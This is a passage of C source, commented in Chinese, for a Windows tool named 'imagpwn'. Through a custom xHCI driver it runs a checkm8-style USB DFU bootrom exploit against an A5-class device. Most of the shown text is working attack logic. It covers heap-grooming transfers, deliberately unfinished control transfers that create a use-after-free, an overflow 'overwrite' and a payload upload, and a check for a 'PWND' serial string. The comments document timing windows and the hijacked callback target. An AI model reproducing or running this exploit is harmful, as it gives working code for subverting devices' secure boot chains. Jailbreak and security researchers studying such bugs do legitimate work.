                    memset(data, 0x41, (size_t)(padding - s6));
                    do_ctrl_out(0x00, 0x00, 0, 0, (int)(padding - s6), data, &c6);
                    printf("      [A6] push %lu cc=%lu%s\n", padding - s6, c6,
                           c6 == 6 ? "  ← 命中 STALL！" : "");
                    if (c6 == 6) { hit6 = 1; break; }
                }
                do_ctrl_out(0x21, 1, 0, 0, 0x40, data, &c6);   /* 收尾，进入下一轮 */
                Sleep(5);
            }
            printf("      [A6] 结果: %s\n", hit6 ? "命中" : "未命中");
            sent = hit6 ? (unsigned long)padding : 0;
        } else if (getenv("A5X_PARTIAL")) {
            /* ---- 让数据阶段【发不满】----
               参考实现 SETUP wLength=0x680 后发 26 包，但 USB reset 抢在最后一包
               被固件处理完之前落下 → 设备侧 rcvd=0x640 < length=0x680：
               状态仍是 8、data-phase 全局量（缓冲指针/长度/ifnum）仍然有效，
               reset 回调才走 DFU 退出 → 释放 io_buffer → 留下 stale 指针（UAF）。
               xHCI 发包太快，26 包一定会被处理完（回调把 state 拉回 5、清全局量，
               DFU 不退出也未释放）—— 所以这里【故意只发 25 包】并【不发状态阶段】：
               submit_ctrl 只写 Setup + Data(0x640) 两条 TRB、敲门铃就返回，
               Data Stage TRB 长度到 0x640 即收尾，不会补 Status IN。
               随后外层 USB reset 落下时：state 仍为 8、传输未完成 → UAF 条件成立。 */
            unsigned long npk = getenv("A5X_PARTIAL_PKTS") ? strtoul(getenv("A5X_PARTIAL_PKTS"), NULL, 10) : 25;
            unsigned long dlen = npk * 64;
            unsigned long wpart = getenv("A5X_PARTIAL_WAIT") ? strtoul(getenv("A5X_PARTIAL_WAIT"), NULL, 10) : 300;

            cc = submit_ctrl(0x21, 1, 0, 0, padding + 0x40, data, (int)dlen);
            printf("      [PART] submit 21/01 w=0x%X 只发%lu包=0x%lXB（< wLength，未完成）等 %lums\n",
                   padding + 0x40, npk, dlen, wpart);
            tlog_row(0x21, 1, 0, 0, padding + 0x40, (int)dlen, 0, 0);
            Sleep(wpart);
            sent = dlen;
        } else if (getenv("A5X_BIG_SUBMIT")) {
            /* 对齐参考：ctrlReq_SETUP + 裸 send_out 包 —— SETUP 和 26 个 OUT 包，
               **不发状态阶段**（控制传输故意不结束）。submit_ctrl 只写 Setup TRB +
               Data Stage TRB 并敲门铃立刻返回；等包发完（按抓包 ~1.1ms/包 → 26ms，
               这里等 150ms）后由上层做 USB reset。
               参考正是靠“控制传输未收尾”让 USB reset 触发 manifest 解析 →
               阶段 3 读到 state=7。 */
            unsigned long w8 = getenv("A5X_BIG_SUBMIT_WAIT") ? strtoul(getenv("A5X_BIG_SUBMIT_WAIT"), NULL, 10) : 150;
            cc = submit_ctrl(0x21, 1, 0, 0, padding + 0x40, data, padding + 0x40);
            printf("      [BIG-SUBMIT] 21/01 w=0x%X 已提交，等 %lums\n", padding + 0x40, w8);
            Sleep(w8);
            sent = padding + 0x40;
        } else {
            /* 抓包实测：SETUP(wLength=1664) → 第一包之间有 1304µs，之后每包 ~1.1ms。
               我们原来 setupDelayUs=0，SETUP 和数据同时推；设备来不及为 1664 字节
               分配接收缓冲，包就被丢掉。这个间隙按抓包对齐。 */
            unsigned long sd = getenv("A5X_BIG_SETUP_GAP") ? strtoul(getenv("A5X_BIG_SETUP_GAP"), NULL, 10) : 1300;
            g_asyncSetupDelay = sd;
            cc = async_ctrl(0x21, 1, 0, 0, padding + 0x40, data, win, &sent);
            g_asyncSetupDelay = 0;
        }
        printf("      [FAST-ASYNC] 21/01 w=0x%X 发%d包 cc=%lu sent=0x%lX\n",
               padding + 0x40, (padding + 0x40) / 0x40, cc, sent);
    } else if (getenv("A5X_FAST3")) {
        /* 极速路径：ZLP 之后不做任何状态读取、不打印，直接进阶段 3，
           抢 7→8 那几毫秒的窗口。 */
    } else if (getenv("A5X_FAST_BIG")) {
        /* 状态 7 的窗口只有几毫秒（manifest 一完成就滑到 8，之后新 DNLOAD 会被拒）。
           这里不做任何状态读取、不打印，紧贴 ZLP 直接把那一笔发出去。
           用同步路径：如果设备在 manifest 里拒绝它，我们会拿到超时——正是想要的
           "数据发出去了但传输没完成"。 */
        cc = 0;
        do_ctrl_out_ex(0x21, 1, 0, 0, padding + 0x40, data, padding + 0x40, 150, &cc);
        printf("      [FAST] 21/01 w=0x%X 紧贴 ZLP 发出 cc=%lu  之后状态=%d\n",
               padding + 0x40, cc, a7_dfu_state());
    }

    /* 注意：a7_dfu_state() 和上面这笔 do_ctrl 各自都会发一次 GET_STATUS。
       状态 7 的窗口极短，在 FAST_BIG_ASYNC 路径下连一次都不能读，否则立刻滑到 8。 */
    if (!getenv("A5X_SKIP_GS") && !getenv("A5X_FAST3") && !getenv("A5X_FAST_BIG_ASYNC")) {
        ZeroMemory(buf, sizeof(buf));
        do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
        printf("      get status #1 cc=%lu  状态=%d\n", cc, a7_dfu_state());
        ZeroMemory(buf, sizeof(buf));
        do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
        printf("      get status #2 cc=%lu  状态=%d\n", cc, a7_dfu_state());
    } else if (!getenv("A5X_FAST_BIG_ASYNC")) {
        printf("      跳过 get status x2  状态=%d\n", a7_dfu_state());
    }

    ZeroMemory(data, sizeof(data));
    {
        /* 这一笔必须"发完不等"：Arduino 的 send_out 只发包、不发状态阶段，
           所以设备侧这个 DNLOAD 永远没完成，状态留在 manifest(7)。
           我们如果补上状态阶段，设备会认为传输完成 → 掉回 5(dnload-idle)，
           阶段3 的堆状态就全错了（实测：状态 5 vs 参考 7）。
           wLength 与数据长度相等，不涉及溢出拆分，异步路径可用。 */
        if (getenv("A5X_BIG_FIRST")) {
            /* 已经在 ZLP 之前发过了 */
        } else if (getenv("A5X_FAST_BIG_ASYNC")) {
            /* 已经在 ZLP 之后立刻异步发过了 */
        } else if (getenv("A5X_FAST_BIG")) {
            /* 已经在 ZLP 之后立刻发过了 */
        } else if (getenv("A5X_SKIP_BIG")) {
            printf("      跳过 0x%X 这笔（它会把设备挂死）\n", padding + 0x40);
        } else if (getenv("A5X_RESET_AFTER_BIG")) {
            /* 发完立刻端口复位：设备那边还在等状态阶段，复位能把 EP0 救活，
               同时 SRAM（堆）不受影响 —— 用来验证"数据落没落、状态保不保得住 7"。 */
            unsigned long sent = 0;
            cc = async_ctrl(0x21, 1, 0, 0, padding + 0x40, data, 60000, &sent);
            tlog_mark("reset-after-big");
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
            Sleep(400);
            printf("      21/01 w=0x%X 异步发%d包 cc=%lu sent=0x%lX → 复位后状态=%d（期望 7）\n",
                   padding + 0x40, (padding + 0x40) / 0x40, cc, sent, a7_dfu_state());
        } else if (getenv("A5X_BIG_SYNC")) {
            cc = 0;
            do_ctrl_out_ex(0x21, 1, 0, 0, padding + 0x40, data, padding + 0x40, 200, &cc);
            printf("      21/01 w=0x%X 同步发%d包 cc=%lu  状态=%d（期望 7）\n",
                   padding + 0x40, (padding + 0x40) / 0x40, cc, a7_dfu_state());
        } else {
            unsigned long sent = 0;
            cc = async_ctrl(0x21, 1, 0, 0, padding + 0x40, data, 60000, &sent);
            printf("      21/01 w=0x%X 异步发%d包 cc=%lu sent=0x%lX  状态=%d（期望 7）\n",
                   padding + 0x40, (padding + 0x40) / 0x40, cc, sent, a7_dfu_state());
        }
    }

    /* 参考主循环在 set_global_state 返回后也会做一次 USB 总线复位 + 重新枚举，
       然后才进 heap_occupation（参考 trace 里这里隔了 >65ms 才出现下一条
       GET_STATUS）。少了这次复位，阶段 3 的 no_leak/overwrite 会被挂在阶段 2
       大包残留的半截控制传输上（2026-12-17 实测：no_leak 0xFFFF0020，
       overwrite 只发出 64/128，payload 只发出 640/704）。 */
    if (!getenv("A5X_NO_STAGE_RESET")) {
        printf("      USB reset（set_global_state → heap_occupation）\n");
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        a5x_reset_wait_ms();
    }

    /* ---------------- 阶段 3：heap occupation ---------------- */
    tlog_mark("A5-3");
    printf("[3/3] heap occupation\n");
    /* 参考实现会打印 "DFU state before stage3 = 7"——状态 7 = dfuMANIFEST-SYNC。
       这是阶段 2 是否把设备带对了地方的硬指标，我们直接对比。 */
    if (!getenv("A5X_FAST3")) {
        printf("      >>> 进入阶段3前状态 = %d  （参考是 7）\n", a7_dfu_state());
    }
    if (getenv("A5X_S3_SCRIPT")) {
        run_s3_script(getenv("A5X_S3_SCRIPT"));
        goto a5x_tail;
    }
    if (getenv("A5X_STAGE3_ASYNC")) {
        /* 用异步路径发阶段 3 的两笔溢出包 —— 目的是拿到 sent（同步路径看不到）。
           wLength 仍是 0x40 / 640，实发 0x80 / 704：0xCC 垫包 + 真数据，
           跟抓包里看到的一致（每笔多出一包 = 溢出 64 字节）。 */
        unsigned long sent2 = 0;
        unsigned long win2 = getenv("A5X_S3_WINDOW") ? strtoul(getenv("A5X_S3_WINDOW"), NULL, 10) : 20000;

        if (getenv("A5X_S3_SKIP_NOLEAK")) {
            /* 诊断 A：跳过 no_leak，直接 overwrite。
               用来验证 partial-big/reset 之后 stale 全局量是否还活着：
               overwrite 第二包若变成 ACK（sent=128），说明前面完整 no_leak 的
               Status OUT ZLP 确实是清掉 stale 状态的元凶。 */
            printf("      no_leak(0x81) 跳过（诊断 A5X_S3_SKIP_NOLEAK）\n");
        } else if (getenv("A5X_S3_PARTIAL_IN")) {
            /* 诊断 B：用 async 实现“半截 no_leak”：
               SETUP wLength=129 + Data Stage 只给 64B（发一个 IN 包），
               async_ctrl 内部等待后 Stop EP + Restart EP0，不会像无 Status 的
               submit_ctrl 那样把主机 EP0 卡死。
               注意：xHC 在 64B 数据阶段完成后会立刻发 Status Stage 的 OUT ZLP，
               它是否被设备当数据包处理（清 stale 全局量）需实测 cc/sent 判断。 */
            unsigned long sent_nl = 0;
            unsigned long win_nl = getenv("A5X_S3_NOLEAK_WIN") ? strtoul(getenv("A5X_S3_NOLEAK_WIN"), NULL, 10) : 1500;
            busy_us(350);
            g_asyncDataLen = 64;
            g_asyncSetupDelay = 0;
            cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, win_nl, &sent_nl);
            g_asyncDataLen = 0;
            printf("      no_leak(0x81) async 单包(Data64/w=129) cc=%lu sent=%lu resid=0x%lX\n",
                   cc, sent_nl, g_lastResid);
            busy_us(280);
        } else {
            ZeroMemory(buf, sizeof(buf));
            do_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, buf, &cc);
            printf("      no_leak(前置) cc=%lu\n", cc);
        }

        memset(data, 0xCC, 0x40);
        memcpy(data + 0x40, g_a5_overwrite, 0x40);
        g_asyncDataLen = 0x80;
        g_asyncSetupDelay = 400;          /* 抓包：overwrite 的 SETUP→第一包 424µs */
        cc = async_ctrl(0x00, 0x00, 0, 0, 0x40, data, win2, &sent2);
        g_asyncDataLen = 0;
        g_asyncSetupDelay = 0;
        printf("      overwrite(128B/64) sent=%lu cc=%lu\n", sent2, cc);

        memset(data, 0xCC, 0x40);
        memcpy(data + 0x40, payload, 640);
        g_asyncDataLen = 704;
        g_asyncSetupDelay = 1300;         /* 抓包：payload 的 SETUP→第一包 1324µs */
        cc = async_ctrl(0x21, 1, 0, 0, 640, data, win2, &sent2);
        g_asyncDataLen = 0;
        g_asyncSetupDelay = 0;
        printf("      payload(704B/640)  sent=%lu cc=%lu\n", sent2, cc);
    } else if (getenv("A5X_SUBMIT3")) {
        /* ---- checkm8 收尾三连：全部 submit ----
           只提交 SETUP(+DATA)，不等完成、不发 Stop EP、不复位端点。
           每一笔都留在 EP0 环上不完成；下一笔的 SETUP 到达设备时把上一笔顶掉，
           设备侧被打断的那个 DFU 任务结构才会被改坏。
           时序对齐参考实现：350µs / 280µs / 600µs。 */
        busy_us(350);
        cc = submit_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 0);
        printf("      submit_leak(0x81)  cc=%lu\n", cc);

        busy_us(280);
        cc = submit_ctrl(0x00, 0x00, 0, 0, 0x40, g_a5_overwrite, 0);
        printf("      submit_overwrite   cc=%lu\n", cc);

        busy_us(600);
        cc = submit_ctrl(0x21, 1, 0, 0, 640, payload, 0);
        printf("      submit_payload     cc=%lu\n", cc);
    } else {
        ZeroMemory(buf, sizeof(buf));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, buf, &cc);
        printf("      no_leak(前置) cc=%lu\n", cc);

    /* overwrite：00/00，wLength=0x40，先垫 0xCC 再发真数据 */
    /* Arduino 的 send_out 只等包被 ACK，不等状态阶段。
       00/00 这种非法请求设备永远不会给状态阶段，所以我们也不能等 —— 用异步发。 */
    memset(data, 0xCC, 0x40);
    memcpy(data + 0x40, g_a5_overwrite, 0x40);
    {
        /* 必须走同步路径：只有它会把 dataLen>wLength 拆成 [wLength][64][64]... 多个 TRB。
           异步路径单个 TRB 超长会被硬件判 cc=27（Length Invalid）。
           超时压到 30ms —— 两个包早就发出去了，只是不等那个永远不会来的状态阶段。 */
        cc = 0;
        do_ctrl_out_ex(0x00, 0x00, 0, 0, 0x40, data, 0x80, 30, &cc);
        printf("      overwrite(00/00, 128B/64) cc=%lu\n", cc);
    }

    /* payload：21/01，wLength=640，先垫 0xCC 再发 640 字节（同样不等状态阶段） */
    memset(data, 0xCC, 0x40);
    memcpy(data + 0x40, payload, 640);
    {
        cc = 0;
        do_ctrl_out_ex(0x21, 1, 0, 0, 640, data, 640 + 0x40, 2000, &cc);
        printf("      payload(704B/640) cc=%lu\n", cc);
    }
    }

a5x_tail:
    /* 参考 heap_occupation() 最后一包 send_out 返回后立刻 setUsbTaskState(RESET_DEVICE)，
       中间不休息。A5X_TAIL_FAST=1 时同样立即复位，A5X_TAIL_WAIT 调复位后等待。 */
    if (!getenv("A5X_TAIL_FAST")) Sleep(200);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(getenv("A5X_TAIL_WAIT") ? strtoul(getenv("A5X_TAIL_WAIT"), NULL, 10) : 500);
    /* A5X_TAIL_SUSP_MS：清 USBCMD.RS 停掉 SOF，让总线静默 ≥4ms 触发设备 USB suspend
       （GINTSTS bit 0x800 → FUN_3f007664(1) → iface+0x34 回调，即 overwrite 的目标），
       再恢复 RS。用于验证 payload 是否真被 +0x34 → 0x34000000 调起来。 */
    if (getenv("A5X_TAIL_SUSP_MS")) {
        unsigned long ms = strtoul(getenv("A5X_TAIL_SUSP_MS"), NULL, 10);
        unsigned long cl = rdreg(0x00) & 0xFF;
        unsigned long cmd = rdreg(cl);
        unsigned long args[2];
        args[0] = cl; args[1] = cmd & ~1UL;
        ioctl(IMAG_XHCI_WRREG, args, sizeof(args), NULL, 0, NULL);
        Sleep((DWORD)ms);
        args[1] = cmd | 1UL;
        ioctl(IMAG_XHCI_WRREG, args, sizeof(args), NULL, 0, NULL);
        Sleep(30);
        printf("  [susp] USBCMD=0x%lX，停 RS %lu ms 后恢复\n", cmd, ms);
    }
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  之后串号: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND:[")) { printf("  >>> OK: pwned <<<\n"); return 0; }
    return 7;
}

/* ============ A5 stall 之后的状态探测 ============
   背景：stall(02/03) 之后，
         02/03（纯 SETUP）  → cc=6 STALL   ← 设备还在回应
         21/01（纯 SETUP）  → cc=4 无响应
         GET_STATUS（有数据）→ cc=4 无响应
   说明设备没死，只是对某些请求的处置变了。这条命令把组合逐条试一遍，
   每试一条就用 02/03 复查一次存活，一旦不应答立刻停。

   用法：xtest a5probe <port> */

static int a5probe_run(unsigned long port)
{
    unsigned long die[2], cc = 0;
    unsigned char buf[0x200];
    char ser[256];
    int alive = 1;

    /* 默认走寻址模式：裸模式(BSR=1)的插槽停在 Default，STALL 之后
       Reset Endpoint 会被拒，恢复不了。要裸模式请设 A5SP_BARE。 */
    {
        unsigned long bsr = getenv("A5SP_BARE") ? 1 : 0;
        ioctl(IMAG_XHCI_SETBSR, &bsr, sizeof(bsr), NULL, 0, NULL);
        printf("BSR=%lu (%s)\n", bsr, bsr ? "裸模式" : "寻址模式");
    }

    die[0] = port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    read_serial(ser, sizeof(ser));
    printf("dev: %s\n", ser[0] ? ser : "(读不到)");

    printf("\n[0] 基准：stall 之前的状态\n");
    ZeroMemory(buf, sizeof(buf));
    do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
    printf("    GET_STATUS        cc=%lu  state=%d\n", cc, (int)buf[4]);

    printf("\n[1] 发 stall（02/03 wIndex=0x80）\n");
    cc = 0;
    if (getenv("A5SP_ASYNC")) {
        /* 只推 SETUP、不发状态阶段就掐断 —— 模拟 Arduino 的 ctrlReq(total=0)。
           设备侧这个请求永远不会"完成"，request 对象可能就挂在那里。 */
        unsigned long sent = 0;
        cc = async_ctrl(0x02, 3, 0, 0x80, 0, NULL, 1500, &sent);
        printf("    stall(异步不发状态) cc=%lu  %s\n", cc,
               cc == 26 ? "(Stopped，符合预期)" : "(其他)");
    } else if (getenv("A5SP_INVALID")) {
        /* 对照：换一个"同样会被 STALL、但语义不同"的请求。
           如果这一条之后数据阶段还能用，说明问题出在 SET_FEATURE(HALT)
           这个语义（它真的把 EP0 挂了），而不是"被 STALL 过"这件事本身。 */
        do_ctrl_out(0x21, 0x99, 0, 0, 0, NULL, &cc);
        printf("    无效请求 21/99    cc=%lu  %s\n", cc, cc == 6 ? "(STALL，符合预期)" : "(异常)");
    } else {
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("    stall             cc=%lu  %s\n", cc, cc == 6 ? "(STALL，符合预期)" : "(异常)");
    }

    printf("\n[2] stall 之后逐条试探（每条后复查存活）\n");
    printf("    %-38s %-6s %s\n", "请求", "结果", "存活");

#define PROBE(label, call) do { \
        cc = 0xDEAD; \
        call; \
        printf("    %-38s cc=%-4lu ", label, cc); \
        { \
            unsigned long hc = 0; \
            do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &hc); \
            alive = (hc == 6); \
            printf("%s\n", alive ? "OK" : "断了"); \
            if (!alive) { printf("    —— 设备不再应答，后面不再测 ——\n"); } \
        } \
    } while (0)

    PROBE("02/03 纯 SETUP（复查本身）", do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc));

    if (alive) PROBE("A1/03 GET_STATUS len=6",
        do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc));

    if (alive) PROBE("21/01 DNLOAD len=0 (ZLP)",
        do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc));

    if (alive) {
        memset(buf, 0, sizeof(buf));
        PROBE("21/01 DNLOAD len=64 数据64",
            do_ctrl_out_ex(0x21, 1, 0, 0, 64, buf, 64, 300, &cc));
    }

    if (alive) {
        memset(buf, 0, sizeof(buf));
        PROBE("21/01 DNLOAD len=64 数据128（溢出）",
            do_ctrl_out_ex(0x21, 1, 0, 0, 64, buf, 128, 300, &cc));
    }

    if (alive) PROBE("80/06 GET_DESC len=0x40",
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, buf, &cc));

    if (alive) PROBE("00/00 非法标准请求 len=64 数据128",
        do_ctrl_out_ex(0x00, 0x00, 0, 0, 64, buf, 128, 300, &cc));

    if (alive) PROBE("02/01 CLEAR_FEATURE idx=0x80",
        do_ctrl_out(0x02, 1, 0, 0x80, 0, NULL, &cc));

    if (alive) PROBE("21/01 DNLOAD len=64 idx=0x80",
        do_ctrl_out_ex(0x21, 1, 0, 0x80, 64, buf, 64, 300, &cc));

    if (alive) PROBE("A1/03 GET_STATUS（最后复查）",
        do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc));

#undef PROBE

    printf("\n[3] 收尾：端口复位后能否恢复\n");
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(500);
    cc = 0;
    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("    复位后 02/03      cc=%lu  %s\n", cc, cc == 6 ? "(恢复)" : "(仍不通)");
    ZeroMemory(buf, sizeof(buf));
    do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
    printf("    复位后 GET_STATUS cc=%lu  state=%d\n", cc, (int)buf[4]);

    return 0;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    SetConsoleOutputCP(65001);      /* 中文输出不乱码（cmd 默认 936） */
    h = CreateFileA("\\\\.\\ImagXhci", GENERIC_READ | GENERIC_WRITE, 0, NULL,
                    OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        /* 面向普通用户：说人话，不要让人对着 0x5 猜 */
        printf("\n  驱动没有就绪（可能是未安装、未接管控制器，或没有以管理员运行）。\n"
               "  请先运行同目录下的「安装驱动并接管.bat」，然后重新运行本程序。\n"
               "  (技术信息: OPEN FAIL err=%lu)\n", GetLastError());
        return 1;
    }

    int r = ioctl(IMAG_XHCI_INIT, NULL, 0, NULL, 0, NULL);
    if (r) {
        printf("\n  驱动已打开但初始化失败（rc=%d）。\n"
               "  通常是控制器被别的程序占用，或需要重新插拔设备后再试。\n", r);
        return 1;
    }

    INFO info;
    ZeroMemory(&info, sizeof(info));
    r = ioctl(IMAG_XHCI_INFO, NULL, 0, &info, sizeof(info), NULL);
    if (r) { printf("INFO rc=%d\n", r); return 1; }

    /* 以 imagpwn.exe 双击运行时（没有参数）默认就是"自动检测 + pwn" */
    {
        static char *gv[2] = { (char *)"imagpwn", (char *)"go" };
        if (argc == 1 && strstr(argv[0], "imagpwn")) { argv = gv; argc = 2; }
    }

    if (argc > 2 && strcmp(argv[1], "rd") == 0) {
        unsigned long off = strtoul(argv[2], NULL, 0);
        printf("RD 0x%lX = 0x%08lX\n", off, rdreg(off));
        return 0;
    }

    if (argc > 3 && strcmp(argv[1], "wr") == 0) {
        unsigned long args[2];
        args[0] = strtoul(argv[2], NULL, 0);
        args[1] = strtoul(argv[3], NULL, 0);
        r = ioctl(IMAG_XHCI_WRREG, args, sizeof(args), NULL, 0, NULL);
        printf("WR 0x%lX <- 0x%08lX rc=%d\n", args[0], args[1], r);
        return 0;
    }

    unsigned long caplen = rdreg(0x00) & 0xFF;
    if (!(argc > 1 && (strcmp(argv[1], "go") == 0 || strcmp(argv[1], "pwn") == 0))) {
        printf("MaxSlots=%lu MaxPorts=%lu caplen=%lu Scratchpads=%lu\n", info.MaxSlots, info.MaxPorts, caplen, info.MaxScratch);
        printf("CmdRing=%08lX EvtRing=%08lX Dcba=%08lX\n", info.CmdRingLo, info.EvtRingLo, info.DcbaLo);
        printf("CRCR@init=%08lX CRCR@now=%08lX USBSTS=%08lX\n", info.CrcrAtInit, info.CrcrNow, info.UsbStsNow);
    }

    if (argc > 2 && strcmp(argv[1], "setaddr") == 0) {
        unsigned long a = (unsigned long)atoi(argv[2]);
        r = ioctl(IMAG_XHCI_SETADDR, &a, sizeof(a), NULL, 0, NULL);
        printf("SETADDR %lu rc=%d\n", a, r);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "stopep") == 0) {
        unsigned long d7[2] = {0, 0};
        r = ioctl(IMAG_XHCI_STOPEP, NULL, 0, d7, sizeof(d7), NULL);
        printf("STOPEP cc=%lu\n", d7[0]);
        if (d7[0] == 1) printf("  => controller knows the endpoint\n");
        else if (d7[0] == 19) printf("  => Context State Error: endpoint state wrong\n");
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "dfuleak") == 0) {
        unsigned long p = (argc > 2) ? strtoul(argv[2], NULL, 10) : 1;
        return cmd_dfuleak(p);
    }

    if (argc > 2 && strcmp(argv[1], "replay") == 0) {
        unsigned long p = (argc > 3) ? strtoul(argv[3], NULL, 10) : 1;
        return cmd_replay(p, argv[2]);
    }

    if (argc > 1 && strcmp(argv[1], "dfutm") == 0) {
        unsigned long p = (argc > 2) ? strtoul(argv[2], NULL, 10) : 1;
        return cmd_dfutm(p);
    }

    if (argc > 1 && strcmp(argv[1], "dfubatch") == 0) {
        unsigned long p = (argc > 2) ? strtoul(argv[2], NULL, 10) : 1;
        return cmd_dfubatch(p);
    }

    if (argc > 2 && strcmp(argv[1], "dfuimg") == 0) {
        unsigned long p = (argc > 3) ? strtoul(argv[3], NULL, 10) : 1;
        return cmd_dfuimg(p, argv[2]);
    }

    if (argc > 1 && strcmp(argv[1], "dfuserial") == 0) {
        unsigned long p = (argc > 2) ? strtoul(argv[2], NULL, 10) : 1;
        return cmd_dfuserial(p);
    }

    if (argc > 1 && strcmp(argv[1], "dfutest6") == 0) {
        unsigned long p = (argc > 2) ? strtoul(argv[2], NULL, 10) : 1;
        return cmd_dfutest6(p);
    }

    if (argc > 1 && strcmp(argv[1], "dfutest5") == 0) {
        unsigned long p = (argc > 2) ? strtoul(argv[2], NULL, 10) : 1;
        return cmd_dfutest5(p);
    }

    if (argc > 1 && strcmp(argv[1], "dfutest4") == 0) {
        unsigned long p = (argc > 2) ? strtoul(argv[2], NULL, 10) : 1;
        return cmd_dfutest4(p);
    }

    if (argc > 1 && strcmp(argv[1], "dfutest2") == 0) {
        unsigned long p = (argc > 2) ? strtoul(argv[2], NULL, 10) : 1;
        return cmd_dfutest2(p);
    }

    if (argc > 1 && strcmp(argv[1], "dfutest") == 0) {
        unsigned long p = (argc > 2) ? strtoul(argv[2], NULL, 10) : 1;
        return cmd_dfutest(p);
    }

    if (argc > 1 && strcmp(argv[1], "caps") == 0) {
        unsigned long cap[40] = {0};
        r = ioctl(IMAG_XHCI_CAPS, NULL, 0, cap, sizeof(cap), NULL);
        printf("CAPS rc=%d\n", r);
        const char *names[] = {"(none)","USB Legacy Support","Supported Protocol","Ext Power Mgmt",
                               "IO Virtualization","Msg Interrupt","Local Mem","USB Debug",
                               "Ext Cap 8","Ext Cap 9","Ext Cap 10"};
        for (int i = 0; i + 1 < 40 && cap[i] != 0xFFFFFFFF; i += 2) {
            unsigned long id = cap[i+1] & 0xFF, nx = (cap[i+1] >> 8) & 0xFF;
            printf("  off=%04lX val=%08lX id=%lu %s next=%lu\n",
                   cap[i], cap[i+1], id, id < 11 ? names[id] : "?", nx);
        }
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "probe") == 0) {
        unsigned long d6[2] = {0, 0};
        r = ioctl(IMAG_XHCI_PROBE, NULL, 0, d6, sizeof(d6), NULL);
        printf("PROBE setTRDeq cc=%lu  disableSlot cc=%lu\n", d6[0], d6[1]);
        if (d6[0] == 11) printf("  => slot NOT enabled\n");
        else if (d6[0] == 1) printf("  => slot OK\n");
        return 0;
    }

    if (argc > 1 && (strcmp(argv[1], "bsr0") == 0 || strcmp(argv[1], "bsr1") == 0)) {
        unsigned long v = (argv[1][3] == '1') ? 1 : 0;
        r = ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
        printf("BSR=%lu rc=%d\n", v, r);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "evalctx") == 0) {
        unsigned long d5[2] = {0, 0};
        r = ioctl(IMAG_XHCI_EVALCTX, NULL, 0, d5, sizeof(d5), NULL);
        printf("EVALCTX rc=%d cc=%lu nt=%08lX\n", r, d5[0], d5[1]);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "cfgep") == 0) {
        unsigned long d4[2] = {0, 0};
        r = ioctl(IMAG_XHCI_CFGEP, NULL, 0, d4, sizeof(d4), NULL);
        printf("CFGEP rc=%d cc=%lu nt=%08lX\n", r, d4[0], d4[1]);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "cmdtest") == 0) {
        unsigned long d3[2] = {0, 0};
        r = ioctl(IMAG_XHCI_CMDTEST, NULL, 0, d3, sizeof(d3), NULL);
        printf("CMDTEST(no doorbell) rc=%d cc=%lu slot=%lu\n", r, d3[0], d3[1]);
        if (r == 0 && d3[0] == 1) printf("  => auto-poll! doorbell may be useless\n");
        else printf("  => doorbell is required\n");
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "noop") == 0) {
        unsigned long d2[2] = {0, 0};
        r = ioctl(IMAG_XHCI_NOOP, NULL, 0, d2, sizeof(d2), NULL);
        printf("NOOP rc=%d cc=%lu evtType=%lu\n", r, d2[0], d2[1]);
        if (d2[0] == 1) printf("  ✓ 环/门铃/端点都正常 —— 问题在控制传输内容或设备\n");
        else if (d2[0] == 0xFFFF0000ul) printf("  X 完全没事件 —— EP0 端点没运行\n");
        else printf("  ? cc=0x%lX evtType=%lu\n", d2[0], d2[1]);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "dump") == 0) {
        unsigned char buf[640];
        DWORD g = 0;
        r = ioctl(IMAG_XHCI_DUMP, NULL, 0, buf, sizeof(buf), &g);
        printf("DUMP rc=%d bytes=%lu\n", r, g);
        if (r) return 1;
        for (int i = 0; i < 64; i++) {
            if (i % 16 == 0) printf("  CMD +%02X:", i);
            printf(" %02X", buf[i]);
            if (i % 16 == 15) printf("\n");
        }
        for (int i = 64; i < 128; i++) {
            if ((i - 64) % 16 == 0) printf("  EVT +%02X:", i - 64);
            printf(" %02X", buf[i]);
            if ((i - 64) % 16 == 15) printf("\n");
        }
        for (int i = 160; i < 224; i++) {
            if ((i - 160) % 16 == 0) printf("  EP0 +%02X:", i - 160);
            printf(" %02X", buf[i]);
            if ((i - 160) % 16 == 15) printf("\n");
        }
        for (int i = 224; i < 288; i++) {
            if ((i - 224) % 16 == 0) printf("  DEV +%02X:", i - 224);
            printf(" %02X", buf[i]);
            if ((i - 224) % 16 == 15) printf("\n");
        }
        for (int i = 288; i < 416; i++) {
